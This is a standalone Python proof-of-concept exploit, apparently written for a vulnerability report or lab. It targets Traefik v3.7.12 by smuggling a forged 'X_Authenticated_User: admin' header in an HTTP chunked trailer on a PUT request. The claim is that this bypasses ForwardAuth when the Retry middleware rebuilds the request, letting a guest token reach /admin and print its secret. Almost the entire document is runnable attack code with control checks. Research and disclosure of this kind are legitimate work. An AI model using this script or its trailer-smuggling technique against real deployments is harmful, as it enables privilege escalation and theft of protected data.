#!/usr/bin/env python3
"""Traefik v3.7.12: request trailers bypass ForwardAuth identity + aliasHeadersStrategy=reject
when the Retry middleware rebuilds the request (mirror.ReusableRequest). Stdlib only."""
import json, socket, sys
from urllib.parse import urlparse

TOKEN = b'Bearer guest-token-0001'

def raw(base, method, path, headers=b'', body_chunked=None, trailer=b''):
    u = urlparse(base); host = u.hostname; port = u.port or 80
    req = method + b' ' + path + b' HTTP/1.1\r\nHost: ' + host.encode() + b'\r\n' + headers
    if body_chunked is not None:
        req += (b'Transfer-Encoding: chunked\r\nConnection: close\r\n\r\n' +
                b'%x\r\n' % len(body_chunked) + body_chunked + b'\r\n0\r\n' + trailer + b'\r\n')
    else:
        req += b'Connection: close\r\n\r\n'
    s = socket.create_connection((host, port), timeout=15)
    s.sendall(req); data = b''
    while True:
        c = s.recv(65536)
        if not c: break
        data += c
    s.close()
    head, _, body = data.partition(b'\r\n\r\n')
    status = int(head.split(b' ', 2)[1])
    return status, body.decode('latin1')

def main():
    if len(sys.argv) != 2:
        print('usage: proof.py http://127.0.0.1:8080'); sys.exit(1)
    base = sys.argv[1]
    auth = b'Authorization: ' + TOKEN + b'\r\n'

    # Users: the sign-in service has a fixed account (guest-token-0001 -> "guest"); nothing to create.
    # Control 1: guest can sign in and is identified as guest.
    st, body = raw(base, b'GET', b'/', auth)
    print('[control] GET / as guest ->', st, body[:120])
    if st != 200 or json.loads(body).get('user') != 'guest':
        print('control failed: guest not signed in'); sys.exit(1)
    # Control 2: guest is denied /admin.
    st, body = raw(base, b'GET', b'/admin', auth)
    print('[control] GET /admin as guest ->', st, body)
    if st != 403:
        print('control failed: /admin not denied'); sys.exit(1)
    # Control 3: spoofing via an aliasing header name is rejected (aliasHeadersStrategy=reject).
    st, body = raw(base, b'GET', b'/admin', auth + b'X_Authenticated_User: admin\r\n')
    print('[control] GET /admin with X_Authenticated_User header ->', st, body.strip())
    if st != 400:
        print('control failed: aliasing header not rejected'); sys.exit(1)
    # Control 4: same trailer on POST (retry does not buffer non-idempotent requests) is dropped.
    st, body = raw(base, b'POST', b'/admin', auth + b'Trailer: X_Authenticated_User\r\n',
                   body_chunked=b'abcd', trailer=b'X_Authenticated_User: admin\r\n')
    print('[control] POST /admin with trailer (streaming path) ->', st, body)
    if st != 403:
        print('control failed: trailer forwarded on streaming path'); sys.exit(1)

    # Gap: idempotent method + chunked body + declared trailer. Retry reads the whole body
    # (mirror.NewReusableRequest), which populates req.Trailer, then clones the request with the
    # filled trailer map; the proxy transport sends it to the backend after the body.
    st, body = raw(base, b'PUT', b'/admin', auth + b'Trailer: X_Authenticated_User\r\n',
                   body_chunked=b'abcd', trailer=b'X_Authenticated_User: admin\r\n')
    print('[gap] PUT /admin as guest with trailer X_Authenticated_User: admin ->', st, body)
    try:
        j = json.loads(body)
    except ValueError:
        j = {}
    if st == 200 and j.get('area') == 'admin' and j.get('user') == 'admin' and j.get('secret'):
        print('SECRET:', j['secret'])
        print('PROOF: OK'); sys.exit(0)
    print('PROOF: FAILED'); sys.exit(1)

main()
